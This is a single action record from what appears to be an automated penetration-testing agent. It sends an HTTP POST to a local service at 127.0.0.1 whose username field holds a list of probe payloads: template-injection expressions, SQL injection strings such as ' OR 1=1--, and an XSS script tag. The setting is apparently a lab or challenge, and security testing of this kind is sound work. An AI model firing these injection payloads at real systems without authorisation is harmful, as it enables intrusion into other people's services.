# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对 POST / username 字段与 GET /password/\u003cpath\u003e 测 SSTI/SQLi 载荷","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"username":"{{params(payload)}}"},"max-body-size":400,"max-requests":8,"method":"POST","redirect-times":0,"regexp":"49|Welcome|not found|User not","url":"http://127.0.0.1:32904/","variables":{"payload":["{{7*7}}","${7*7}","' OR 1=1--","test'","test\" OR \"\"=\"","*']) | select(1)","\u003cscript\u003ealert(1)\u003c/script\u003e"]}},"identifier":"inject_login_username"}
```

